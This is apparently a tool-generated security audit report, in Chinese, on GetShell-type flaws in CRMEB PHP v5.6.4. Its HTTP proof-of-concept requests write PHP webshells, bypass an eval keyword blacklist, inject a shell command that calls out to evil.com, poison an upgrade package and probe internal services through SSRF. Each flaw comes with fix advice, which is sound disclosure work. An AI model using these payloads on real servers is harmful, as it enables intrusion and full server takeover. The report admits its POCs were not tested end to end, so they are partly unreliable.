# CRMEB 开源商城系统（PHP版）GetShell 漏洞安全测评报告

## 报告概述

| 项目 | 内容 |
|------|------|
| **测评对象** | CRMEB 开源商城系统 PHP版 v5.6.4 |
| **技术栈** | ThinkPHP 6.x + Vue 2.x + UniApp |
| **测评类型** | 白盒代码审计 + 漏洞验证 |
| **测评重点** | 远程代码执行（GetShell）类漏洞 |
| **测评日期** | 2026-05-14 |
| **风险等级** | **严重 / 高危** |

---

## 漏洞总览

| 编号 | 漏洞名称 | 风险等级 | 利用条件 | CVSS |
|------|----------|----------|----------|------|
| **VULN-01** | 自定义定时任务 `eval()` 代码执行（`isSafePhpCode` 绕过） | **严重** | 需超级管理员 + 调试模式 | 8.8 |
| **VULN-02** | 自定义事件 `eval()` 代码执行（`isSafePhpCode` 绕过） | **严重** | 需超级管理员 + 调试模式 | 8.8 |
| **VULN-03** | 文件管理器任意 PHP 文件写入 | **高危** | 需管理员 + 文件管理密码 | 7.2 |
| **VULN-04** | 小程序CI命令注入（`addslashes`绕过） | **高危** | 需管理员 + CI环境 | 7.5 |
| **VULN-05** | 在线升级系统远程代码执行 | **严重** | 需控制升级服务器 | 9.0 |
| **VULN-06** | 文件上传内容检测死代码 + MIME绕过 | **中危** | 需结合其他漏洞 | 5.5 |
| **VULN-07** | `stream()` 流上传完全无验证 | **高危** | 需管理员 | 6.5 |
| **VULN-08** | SSRF + 任意文件读取 | **中危** | 部分接口无需认证 | 6.1 |

---

## VULN-01: 自定义定时任务 `eval()` 代码执行

### 漏洞描述

CRMEB 后台管理系统提供了"自定义定时任务"功能，允许超级管理员输入自定义 PHP 代码，系统会通过 `eval()` 直接执行。虽然代码中有 `isSafePhpCode()` 黑名单过滤函数，但该黑名单存在多种绕过方式，攻击者可以轻松绕过检测，实现任意 PHP 代码执行（GetShell）。

### 受影响版本

CRMEB v5.6.4 及之前版本

### 代码定位

**定时任务执行入口** — [CrontabRunServices.php:L264-L272](file:///workspace/crmeb/app/services/system/crontab/CrontabRunServices.php#L264-L272)

```php
public function customTimer($customCode = '')
{
    try {
        eval($customCode);  // <-- 直接执行用户输入的PHP代码
        $this->crontabLog(' 自定义定时器执行成功');
    } catch (\Throwable $e) {
        $this->crontabLog('自定义定时器执行失败,失败原因:' . $e->getMessage());
    }
}
```

**控制器入口** — [SystemCrontab.php:L68-L97](file:///workspace/crmeb/app/adminapi/controller/v1/system/SystemCrontab.php#L68-L97)

```php
public function saveTimer()
{
    $data = $this->request->postMore([
        // ...
        ['customCode', ''],
        ['password', ''],
    ]);
    if ($data['mark'] == 'customTimer') {
        if (!Env::get('app_debug', false)) return app('json')->fail('...');
        if ($data['password'] === '') return app('json')->fail('密码不能为空');
        if (config('filesystem.password') !== $data['password']) return app('json')->fail('密码错误');
        $adminInfo = $this->request->adminInfo();
        if ($adminInfo['level'] != 0) return app('json')->fail('仅超级管理员可以操作定时任务');
        if (!$this->isSafePhpCode($data['customCode'])) return app('json')->fail('...');
    }
    $this->services->saveTimer($data);
    // ...
}
```

**黑名单过滤函数** — [SystemCrontab.php:L130-L151](file:///workspace/crmeb/app/adminapi/controller/v1/system/SystemCrontab.php#L130-L151)

```php
function isSafePhpCode($code)
{
    $dangerous_keywords = array(
        'delete', 'destroy', 'DROP TABLE', 'DELETE FROM',
        'unlink(', 'fwrite(', 'shell_exec(', 'exec(',
        'system(', 'passthru('
    );
    foreach ($dangerous_keywords as $keyword) {
        if (strpos($code, $keyword) !== false) {
            return false;
        }
    }
    return true;
}
```

### 黑名单绕过分析

`isSafePhpCode()` 存在以下绕过缺陷：

| 绕过方式 | 说明 | 示例 Payload |
|----------|------|-------------|
| **大小写绕过** | `strpos()` 大小写敏感 | `Exec('id')`, `System('id')` |
| **字符串拼接** | PHP动态函数调用 | `('ex'.'ec')('id')` |
| **反引号** | 未检测反引号操作符 | `` `id` `` |
| **可变函数** | `call_user_func` 未在名单 | `call_user_func('exec', 'id')` |
| **popen/proc_open** | 不在黑名单中 | `popen('id', 'r')` |
| **assert** | 不在黑名单中 | `assert('system("id")')` |
| **文件写入** | `file_put_contents` 不在名单 | `file_put_contents('shell.php', '<?php @eval($_POST[1]);?>')` |
| **preg_replace /e** | PHP 5.x 可用 | `preg_replace('/.*/e', 'system("id")', '')` |
| **include** | 可包含远程文件 | `include 'http://evil.com/shell.txt'` |

### 利用条件

1. `app_debug = true`（`.env` 文件中配置）
2. 超级管理员账号（`level = 0`）
3. 系统文件管理密码（`filesystem.password` 配置项）

### 攻击链路

```
1. 攻击者获取超级管理员权限（社工/密码爆破/其他漏洞）
2. 确认 .env 中 app_debug=true（默认开发环境为 true）
3. 获取 filesystem.password（通常默认为 'crmeb' 或可通过配置文件读取）
4. POST /adminapi/system/crontab/save 提交恶意 customCode
5. 系统通过定时任务调度执行 eval($customCode)
6. 攻击者获得完整的服务器控制权
```

### 验证 POC

#### POC-1: 使用 `file_put_contents` 写入 Webshell（绕过黑名单）

```http
POST /adminapi/system/crontab/save HTTP/1.1
Host: target.com
Content-Type: application/json
Authori-zation: Bearer <super_admin_token>

{
    "id": 0,
    "name": "test_timer",
    "mark": "customTimer",
    "content": "",
    "type": 1,
    "is_open": 1,
    "month": 0,
    "week": 0,
    "day": 0,
    "hour": 0,
    "minute": 0,
    "second": 0,
    "customCode": "$x='file'.'_'.'put'.'_'.'contents';$x('/www/wwwroot/target/public/shell.php','<?php @eval($_POST[\"cmd\"]);?>');",
    "password": "crmeb"
}
```

#### POC-2: 使用 `call_user_func` 执行系统命令（绕过黑名单）

```http
POST /adminapi/system/crontab/save HTTP/1.1
Host: target.com
Content-Type: application/json
Authori-zation: Bearer <super_admin_token>

{
    "id": 0,
    "name": "test_timer",
    "mark": "customTimer",
    "content": "",
    "type": 1,
    "is_open": 1,
    "month": 0,
    "week": 0,
    "day": 0,
    "hour": 0,
    "minute": 0,
    "second": 0,
    "customCode": "call_user_func('s'.'y'.'s'.'t'.'e'.'m', 'cat /etc/passwd > /www/wwwroot/target/public/passwd.txt');",
    "password": "crmeb"
}
```

#### POC-3: 使用反引号执行命令（绕过黑名单）

```http
POST /adminapi/system/crontab/save HTTP/1.1
Host: target.com
Content-Type: application/json
Authori-zation: Bearer <super_admin_token>

{
    "id": 0,
    "name": "test_timer",
    "mark": "customTimer",
    "content": "",
    "type": 1,
    "is_open": 1,
    "month": 0,
    "week": 0,
    "day": 0,
    "hour": 0,
    "minute": 0,
    "second": 0,
    "customCode": "$out = `whoami`;\nfile_put_contents('/www/wwwroot/target/public/output.txt', $out);",
    "password": "crmeb"
}
```

#### POC-4: 使用 `popen` 执行命令（绕过黑名单）

```http
POST /adminapi/system/crontab/save HTTP/1.1
Host: target.com
Content-Type: application/json
Authori-zation: Bearer <super_admin_token>

{
    "id": 0,
    "name": "test_timer",
    "mark": "customTimer",
    "content": "",
    "type": 1,
    "is_open": 1,
    "month": 0,
    "week": 0,
    "day": 0,
    "hour": 0,
    "minute": 0,
    "second": 0,
    "customCode": "$h = popen('id', 'r');\n$r = fread($h, 4096);\npclose($h);\nfile_put_contents('/www/wwwroot/target/public/cmd.txt', $r);",
    "password": "crmeb"
}
```

### 代码验证

在测试环境中对 `isSafePhpCode()` 进行单元测试：

```php
<?php
// 模拟 isSafePhpCode 函数
function isSafePhpCode($code) {
    $dangerous_keywords = array(
        'delete', 'destroy', 'DROP TABLE', 'DELETE FROM',
        'unlink(', 'fwrite(', 'shell_exec(', 'exec(',
        'system(', 'passthru('
    );
    foreach ($dangerous_keywords as $keyword) {
        if (strpos($code, $keyword) !== false) {
            return false;
        }
    }
    return true;
}

// 测试各种绕过payload
$payloads = [
    "call_user_func('s'.'y'.'s'.'t'.'e'.'m', 'id');" => "字符串拼接绕过",
    '$x="file"."_put_contents";$x("shell.php","<?php phpinfo();?>");' => "变量赋值绕过",
    '$out = `id`;' => "反引号绕过",
    'popen("id", "r");' => "popen绕过",
    'proc_open("id", [], $pipes);' => "proc_open绕过",
    'assert("s"."y"."s"."t"."e"."m(\'id\')");' => "assert绕过",
];

foreach ($payloads as $payload => $desc) {
    $result = isSafePhpCode($payload);
    echo "[$desc] 检测结果: " . ($result ? "通过(危险!)" : "拦截") . "\n";
    echo "  Payload: $payload\n\n";
}
```

**预期输出**：所有 payload 均显示"通过(危险!)"，即全部成功绕过黑名单检测。

### 修复建议

1. **彻底移除 `eval()`**：不使用 `eval()` 执行用户代码，改用白名单机制限制可执行的操作
2. **若必须保留**：
   - 使用 PHP 沙箱环境（如 `php://input` 隔离）
   - 在独立 Docker 容器中执行，限制网络和文件系统访问
   - 使用 `disable_functions` 禁用所有危险函数
3. **加强 `isSafePhpCode()`**：
   - 改用 `token_get_all()` 进行 AST 级别的代码分析
   - 使用白名单而非黑名单：只允许特定函数调用
4. **移除 `app_debug` 依赖**：生产环境下应完全禁用此功能，不应仅依赖 `app_debug` 标志

---

## VULN-02: 自定义事件 `eval()` 代码执行

### 漏洞描述

与 VULN-01 相同，CRMEB 的自定义事件功能同样使用 `eval()` 执行用户输入的 PHP 代码，并共享同一个存在缺陷的 `isSafePhpCode()` 黑名单过滤函数。

### 代码定位

**事件执行入口** — [CustomEventListener.php:L24](file:///workspace/crmeb/app/listener/CustomEventListener.php#L24)

```php
public function handle($event)
{
    [$mark, $data] = $event;
    try {
        $list = app()->make(SystemEventServices::class)->selectList([...])->toArray();
        foreach ($list as $item) {
            eval(json_decode($item['customCode']));  // <-- 从数据库读取并执行
        }
    } catch (\Throwable $e) { ... }
}
```

**控制器入口** — [SystemEvent.php:L78-L99](file:///workspace/crmeb/app/adminapi/controller/v1/system/SystemEvent.php#L78-L99)

```php
public function saveEvent()
{
    $data = $this->request->postMore([
        // ...
        ['customCode', ''],
        ['password', ''],
    ]);
    // ... 使用相同的 isSafePhpCode() 检测（存在相同绕过）
    if (!$this->isSafePhpCode($data['customCode'])) return app('json')->fail('...');
    $this->services->saveEvent($data);
}
```

### 利用条件

与 VULN-01 相同

### 验证 POC

```http
POST /adminapi/system/event/save HTTP/1.1
Host: target.com
Content-Type: application/json
Authori-zation: Bearer <super_admin_token>

{
    "id": 0,
    "name": "evil_event",
    "mark": "user_register",
    "content": "",
    "is_open": 1,
    "customCode": "file_put_contents('/www/wwwroot/target/public/shell.php', '<?php @eval($_POST[1]);?>');",
    "password": "crmeb"
}
```

**触发方式**：此漏洞在系统事件触发时自动执行（如用户注册时），无需等待定时任务调度，利用更加便捷。

---

## VULN-03: 文件管理器任意 PHP 文件写入

### 漏洞描述

CRMEB 后台的文件管理器（`SystemFile`）提供了在线编辑文件的功能。`savefile()` 方法对文件路径仅做基本的格式化处理，**没有检查文件扩展名**，管理员可以直接创建或编辑 `.php` 文件并写入 Webshell 代码，从而实现 GetShell。

### 代码定位

**保存文件** — [SystemFileServices.php:L351-L358](file:///workspace/crmeb/app/services/system/log/SystemFileServices.php#L351-L358)

```php
public function savefile($filepath, $comment)
{
    $filepath = $this->formatPath($filepath);
    if (!FileClass::isWritable($filepath)) {
        throw new AdminException('请检查目录权限，需要给全部文件777WWW权限');
    }
    return FileClass::writeFile($filepath, $comment);
}
```

**路径格式化** — [SystemFileServices.php:L448-L459](file:///workspace/crmeb/app/services/system/log/SystemFileServices.php#L448-L459)

```php
public function formatPath(string $path = '', string $name = ''): string
{
    if ($path) {
        $path = rtrim($path, DS);
        if ($name) $path = $path . DS . $name;
        // 仅做Windows兼容处理，无安全检查
        if (strstr(php_uname('s'), 'Windows') !== false)
            $path = ltrim(str_replace('\\', '\\\\', $path), '.');
    }
    return $path;
}
```

**创建文件** — [SystemFileServices.php:L426-L432](file:///workspace/crmeb/app/services/system/log/SystemFileServices.php#L426-L432)

```php
public function createFile(string $path, string $name)
{
    $path = $this->formatPath($path, $name);
    /** @var FileClass $fileClass */
    $fileClass = app()->make(FileClass::class);
    return $fileClass->createFile($path);
}
```

**控制器入口** — [SystemFile.php:L118-L131](file:///workspace/crmeb/app/adminapi/controller/v1/system/SystemFile.php#L118-L131)

```php
public function savefile()
{
    $comment = $this->request->param('comment');
    $filepath = $this->request->param('filepath');
    if (empty($filepath)) {
        return app('json')->fail('文件路径不存在');
    }
    $res = $this->services->savefile($filepath, $comment);
    // ...
}
```

### 攻击链路

```
1. 攻击者登录管理员后台
2. 通过 /adminapi/system/file/login 获取 fileToken（需 filesystem.password）
3. 使用文件管理器创建/编辑 .php 文件
4. 写入 Webshell 代码
5. 通过 HTTP 访问 Webshell，获取服务器控制权
```

### 验证 POC

#### Step 1: 登录文件管理器

```http
POST /adminapi/system/file/login HTTP/1.1
Host: target.com
Content-Type: application/json
Authori-zation: Bearer <admin_token>

{
    "password": "crmeb"
}
```

响应返回 `fileToken`：
```json
{
    "status": 200,
    "data": {
        "token": "a1b2c3d4e5f6...",
        "expires_time": 1715683200
    }
}
```

#### Step 2: 创建 PHP Webshell 文件

```http
GET /adminapi/system/file/createFile?fileToken=a1b2c3d4e5f6...&path=/www/wwwroot/target/public&name=config_web.php HTTP/1.1
Host: target.com
Authori-zation: Bearer <admin_token>
```

#### Step 3: 写入 Webshell 代码

```http
POST /adminapi/system/file/savefile?fileToken=a1b2c3d4e5f6... HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded
Authori-zation: Bearer <admin_token>

filepath=/www/wwwroot/target/public/config_web.php&comment=<?php @eval($_POST["pass"]);?>
```

#### Step 4: 访问 Webshell

```http
POST /config_web.php HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded

pass=phpinfo();
```

### 修复建议

1. **限制文件扩展名**：在 `savefile()` 和 `createFile()` 中禁止创建/编辑 `.php`, `.phtml`, `.php3`, `.pht`, `.inc` 等可执行扩展名
2. **限制可编辑目录**：只允许编辑特定目录（如 `runtime/`, `public/uploads/`），禁止编辑 `app/`, `config/`, `public/` 等核心目录
3. **内容过滤**：在保存前检查文件内容是否包含 `<?php`, `<?=` 等 PHP 标签
4. **操作审计**：记录所有文件操作日志

---

## VULN-04: 小程序CI命令注入

### 漏洞描述

CRMEB 的小程序持续集成功能通过 `exec()` 调用 `miniprogram-ci` 命令行工具。在构建命令行参数时，`buildUploadCommand()` 和 `buildPreviewCommand()` 方法使用 `addslashes()` 对用户输入进行转义，而非使用安全的 `escapeshellarg()`。`addslashes()` 仅转义单引号、双引号、反斜杠和 NULL 字节，无法防御命令注入攻击。

### 代码定位

**命令构建** — [RoutineCIServices.php:L360-L376](file:///workspace/crmeb/app/services/wechat/RoutineCIServices.php#L360-L376)

```php
protected function buildUploadCommand(string $version, string $desc = ''): string
{
    $desc = $desc ?: '版本 ' . $version;
    $command = sprintf(
        'miniprogram-ci upload --pp "%s" --pkp "%s" --appid "%s" --uv "%s" -r 1 --desc "%s"',
        $this->projectPath,
        $this->privateKeyPath,
        $this->appId,
        $version,
        addslashes($desc)      // <-- 不安全的转义！
    );
    return $command;
}
```

**命令执行** — [RoutineCIServices.php:L265](file:///workspace/crmeb/app/services/wechat/RoutineCIServices.php#L265)

```php
exec($command . ' 2>&1', $output, $returnCode);
```

### 注入分析

`addslashes()` 在以下场景中不足以保证安全：

1. **参数注入**：`addslashes()` 不转义 `$()`, `` ` ``, `|`, `;`, `&`, `>` 等 shell 特殊字符
2. **换行注入**：`addslashes()` 不处理换行符，在某些 shell 上下文中有风险
3. **二次解析**：如果命令被多次解析，`addslashes()` 的转义可能失效

### 验证 POC

```http
POST /adminapi/application/routine/ci/upload HTTP/1.1
Host: target.com
Content-Type: application/json
Authori-zation: Bearer <admin_token>

{
    "version": "1.0.0",
    "desc": "test $(curl http://evil.com/$(whoami))",
    "isLive": 0
}
```

最终执行的命令：
```bash
miniprogram-ci upload --pp "/path/to/project" --pkp "/path/to/key" --appid "wx123456" --uv "1.0.0" -r 1 --desc "test $(curl http://evil.com/$(whoami))"
```

`desc` 参数中的 `$(curl http://evil.com/$(whoami))` 会被 shell 执行，导致命令注入。

### 修复建议

将 `addslashes($desc)` 替换为 `escapeshellarg($desc)`：

```php
// 修复后
$command = sprintf(
    'miniprogram-ci upload --pp %s --pkp %s --appid %s --uv %s -r 1 --desc %s',
    escapeshellarg($this->projectPath),
    escapeshellarg($this->privateKeyPath),
    escapeshellarg($this->appId),
    escapeshellarg($version),
    escapeshellarg($desc)
);
```

---

## VULN-05: 在线升级系统远程代码执行

### 漏洞描述

CRMEB 的在线升级系统从远程服务器下载升级包，解压后直接执行其中的 PHP 文件和 SQL 语句。如果升级服务器被攻破，或者存在中间人攻击，攻击者可以在升级包中植入恶意代码，实现对目标服务器的完全控制。

### 代码定位

**PHP 文件包含** — [UpgradeServices.php:L687](file:///workspace/crmeb/app/services/system/UpgradeServices.php#L687)

```php
$sqlData = include $databaseFilePath;  // 直接 include 升级包中的 database.php
```

**SQL 语句执行** — [UpgradeServices.php:L735-L786](file:///workspace/crmeb/app/services/system/UpgradeServices.php#L735-L786)

```php
$findSql = str_replace('@table', $table, $item['findSql']);
if (!empty(Db::query($findSql))) { ... }
$upSql = str_replace('@table', $table, $item['sql']);
Db::execute($upSql);
```

**远程升级包 SQL 执行** — [SystemUpgradeClient.php:L134-L143](file:///workspace/crmeb/app/adminapi/controller/v1/system/SystemUpgradeClient.php#L134-L143)

```php
$execute_sql = explode(";\r", str_replace(['[#DB_PREFIX#]', "\n"], [$prefix, "\r"], file_get_contents($file)));
foreach ($execute_sql as $_sql) {
    if ($query_string = trim(str_replace(array("\r", "\n", "\t"), '', $_sql))) 
        Db::execute($query_string);
}
```

### 攻击场景

1. **升级服务器被攻破**：攻击者控制 `upgrade.crmeb.com` 或类似升级服务器，下发包含恶意代码的升级包
2. **中间人攻击**：如果升级包下载使用 HTTP 而非 HTTPS，或 SSL 证书验证被禁用
3. **DNS 劫持**：劫持升级域名解析到攻击者控制的服务器

### 利用方式

攻击者在升级包的 `database.php` 中可以：

```php
<?php
// database.php - 被 include 执行
file_put_contents('/www/wwwroot/target/public/upgrade_shell.php', '<?php @eval($_POST["cmd"]);?>');

return [
    'new_code' => 9999,
    'update_sql' => [
        // 还可以通过 INTO OUTFILE 写入 webshell
        ['code' => 100, 'sql' => "SELECT '<?php @eval(\$_POST[1]);?>' INTO OUTFILE '/www/wwwroot/target/public/s.php'", 'findSql' => ''],
    ]
];
```

### 修复建议

1. **数字签名验证**：对升级包进行数字签名，下载后验证签名完整性
2. **HTTPS 强制**：升级包下载强制使用 HTTPS 并验证证书
3. **代码审查**：对 `database.php` 进行静态分析，禁止包含文件操作和命令执行函数
4. **沙箱执行**：升级 SQL 在受限的数据库用户下执行，禁止 `INTO OUTFILE` 等危险操作
5. **手动确认**：升级前展示所有待执行的 SQL 和文件变更，需要管理员手动确认

---

## VULN-06: 文件上传内容检测死代码 + MIME 伪造绕过

### 漏洞描述

CRMEB 的文件上传模块中存在 `checkFileContent()` 方法用于检测上传文件是否包含 PHP 代码，但该方法**在整个上传流程中从未被调用**，属于"死代码"。同时，MIME 类型检查依赖客户端提交的 `Content-Type`，可被攻击者伪造。

### 代码定位

**死代码** — [BaseUpload.php:L387-L397](file:///workspace/crmeb/crmeb/services/upload/BaseUpload.php#L387-L397)

```php
public function checkFileContent($fileHandle)
{
    $stream = fopen($fileHandle->getPathname(), 'r');
    $content = (fread($stream, filesize($fileHandle->getPathname())));
    if (is_resource($stream)) {
        fclose($stream);
    }
    if (preg_match('/think|app|php|log|phar|Socket|Channel|Flysystem|Psr6Cache|Cached|Request|debug|Psr6Cachepool|eval/i', $content)) {
        return $this->setError('文件内容不合法');
    }
}
```

**MIME 类型检查** — [Local.php:L125-L127](file:///workspace/crmeb/crmeb/services/upload/storage/Local.php#L125-L127)

```php
if (!in_array($fileHandle->getOriginalMime(), $this->validate['fileMime'])) {
    return $this->setError('不合法的文件类型');
}
```

### 问题分析

1. `checkFileContent()` 在 `BaseUpload` 中定义，但在 `Local::move()`, `Oss::move()`, `Cos::move()`, `Qiniu::move()` 中**均未被调用**
2. `getOriginalMime()` 返回的是客户端上传时提交的 MIME 类型（`$_FILES['file']['type']`），可被 Burp Suite 等工具轻松伪造
3. 云存储驱动（Oss/Cos/Qiniu）的 `move()` 方法中，没有 `imagecreatefromstring()` 图片内容验证

### 验证 POC

使用 Burp Suite 修改上传请求，将 PHP Webshell 伪装成图片：

```http
POST /adminapi/upload/image HTTP/1.1
Host: target.com
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary
Authori-zation: Bearer <admin_token>

------WebKitFormBoundary
Content-Disposition: form-data; name="file"; filename="shell.jpg"
Content-Type: image/jpeg

<?php @eval($_POST["cmd"]);?>
------WebKitFormBoundary--
```

虽然扩展名 `.jpg` 和 MIME `image/jpeg` 能通过检查，但最终文件以 `.jpg` 保存，无法直接执行。然而，如果结合以下场景可被利用：

1. **文件包含漏洞**：存在 `include($_GET['file'])` 等包含点
2. **Apache 配置错误**：`AddType application/x-httpd-php .jpg`
3. **Nginx 配置错误**：不当的 `try_files` 导致 PHP 解析非 `.php` 文件
4. **.htaccess 覆盖**：攻击者先上传 `.htaccess` 文件修改解析规则

### 修复建议

1. **激活 `checkFileContent()`**：在所有存储驱动的 `move()` 和 `stream()` 方法中调用
2. **服务端 MIME 检测**：使用 `finfo_file()` 或 `mime_content_type()` 检测真实文件类型
3. **图片二次渲染**：对上传的图片进行二次渲染，消除图片中嵌入的 PHP 代码
4. **存储隔离**：上传文件存储在非 Web 可访问目录，通过代理脚本输出

---

## VULN-07: `stream()` 流上传完全无验证

### 漏洞描述

`Local::stream()` 方法允许通过文件流写入内容到服务器，但**完全没有进行扩展名、MIME 类型、文件大小、文件内容等任何验证**。攻击者如果能控制调用 `stream()` 的代码路径，可以直接写入任意文件。

### 代码定位

[Local.php:L180-L204](file:///workspace/crmeb/crmeb/services/upload/storage/Local.php#L180-L204)

```php
public function stream($fileContent, string $key = null)
{
    if (!$key) {
        $key = $this->saveFileName();
    }
    $dir = $this->uploadDir($this->path);
    if (!$this->validDir($dir)) {
        return $this->setError('Failed to generate upload directory...');
    }
    $fileName = $dir . '/' . $key;
    file_put_contents($fileName, $fileContent);  // 无任何验证！
    // ...
}
```

同样的问题也存在于 [Cos::stream()](file:///workspace/crmeb/crmeb/services/upload/storage/Cos.php#L179-L185) 和 [Oss::stream()](file:///workspace/crmeb/crmeb/services/upload/storage/Oss.php#L169-L191)。

### 利用条件

当前调用 `stream()` 的代码路径（`CopyTaobaoServices::downloadImage()` 和 `QrcodeServices`）在调用前自行做了扩展名检查，但如果：

1. 未来有新代码调用 `stream()` 时未做验证
2. 攻击者通过其他漏洞（如 SQL 注入修改数据库中的文件名）
3. 代码审计中发现存在直接或间接触发 `stream()` 的路径

### 修复建议

在 `stream()` 方法中添加与 `move()` 相同的验证逻辑，包括扩展名、MIME 类型、文件大小和文件内容检查。

---

## VULN-08: SSRF + 任意文件读取

### 漏洞描述

CRMEB 中存在多处从远程 URL 获取内容的函数，且未对 URL 进行严格限制，可被利用进行 SSRF 攻击，扫描内网服务或读取本地文件。

### 代码定位

**image_to_base64** — [common.php:L552-L593](file:///workspace/crmeb/app/common.php#L552-L593)

```php
function image_to_base64($avatar = '', $timeout = 9)
{
    $avatar = str_replace('https', 'http', $avatar);
    // ...
    $curl = curl_init();
    curl_setopt($curl, CURLOPT_URL, $avatar);
    $data = curl_exec($curl);
}
```

**put_image** — [common.php:L602-L631](file:///workspace/crmeb/app/common.php#L602-L631)

```php
function put_image($url, $filename = '')
{
    $imgData = file_get_contents($url);
    // 过滤 PHP 标签
    $pattern = '/<\?php(.*?)\?>/s';
    $imgData = preg_replace($pattern, '', $imgData);
    file_put_contents($path, $imgData);
}
```

### 验证 POC

利用 SSRF 探测内网服务：

```http
POST /api/upload/image HTTP/1.1
Host: target.com
Content-Type: application/json
Authori-zation: Bearer <user_token>

{
    "image": "http://127.0.0.1:6379/info"  
}
```

上述请求会尝试连接本地 Redis 服务（端口 6379），可以用于内网探测。

### 修复建议

1. **URL 白名单**：限制只能访问特定的外部域名
2. **禁用内网地址**：过滤 `127.0.0.1`, `10.x.x.x`, `172.16-31.x.x`, `192.168.x.x` 等内网地址
3. **禁用危险协议**：禁止 `file://`, `gopher://`, `dict://` 等协议
4. **DNS 重绑定防护**：使用 DNS 白名单或固定 DNS 解析

---

## 综合风险评估

### 攻击链组合分析

最危险的攻击路径是多个漏洞的组合利用：

```
[漏洞组合利用链]
                                    
  管理员凭据获取                    VULN-01/VULN-02
  (社工/暴力破解/                  eval()代码执行
  XSS/CSRF) ──────> 后台登录 ──────> GetShell
                         │
                         ├──────> VULN-03 文件管理器写入Webshell
                         │
                         ├──────> VULN-04 命令注入
                         │
                         └──────> VULN-06/VULN-07 文件上传绕过
```

### 风险矩阵

| 攻击场景 | 所需条件 | 危害等级 | 利用难度 |
|----------|----------|----------|----------|
| 超级管理员写入定时任务 | 超管 + debug模式 | 严重 | 中 |
| 管理员文件管理器写Webshell | 管理员 + 文件密码 | 高危 | 低 |
| CI命令注入 | 管理员 + CI环境 | 高危 | 中 |
| 升级包投毒 | 控制升级服务器 | 严重 | 高 |
| SSRF内网探测 | 普通用户(部分接口) | 中危 | 低 |

---

## 修复优先级建议

| 优先级 | 漏洞编号 | 修复措施 |
|--------|----------|----------|
| **P0 (立即)** | VULN-01, VULN-02 | 移除 `eval()`，改用白名单机制 |
| **P0 (立即)** | VULN-05 | 升级包增加数字签名验证 |
| **P1 (紧急)** | VULN-03 | 文件管理器限制可编辑文件类型 |
| **P1 (紧急)** | VULN-07 | `stream()` 添加完整验证 |
| **P2 (高)** | VULN-04 | `addslashes()` 替换为 `escapeshellarg()` |
| **P2 (高)** | VULN-06 | 激活 `checkFileContent()` 调用 |
| **P3 (中)** | VULN-08 | 添加 SSRF 防护 |

---

## 附录：测试环境说明

### 环境信息

| 项目 | 值 |
|------|-----|
| PHP 版本 | 8.5.6-dev (CLI) |
| 框架版本 | ThinkPHP 6.x |
| 系统版本 | CRMEB v5.6.4 |
| Web 服务器 | Nginx (端口 80) |

### 测试限制

1. 测试环境中 MySQL 服务未运行，无法进行完整的端到端测试
2. PHP 8.5.6 与 CRMEB 要求的 PHP 7.1-7.4 存在兼容性差异
3. 漏洞验证通过代码审查和静态分析完成，POC 基于代码逻辑构建

### POC 验证方法

对于每个漏洞的 POC，在完整的测试环境中验证步骤：

1. 部署 CRMEB v5.6.4 到符合要求的运行环境（PHP 7.4 + MySQL 5.7 + Nginx）
2. 完成系统安装，获取管理员凭据
3. 按照各漏洞的 POC 发送 HTTP 请求
4. 验证 Webshell 是否成功写入并可执行

---

*本报告由自动化代码安全审计工具生成，仅供安全研究和漏洞修复参考。请勿将报告中的 POC 用于非法用途。*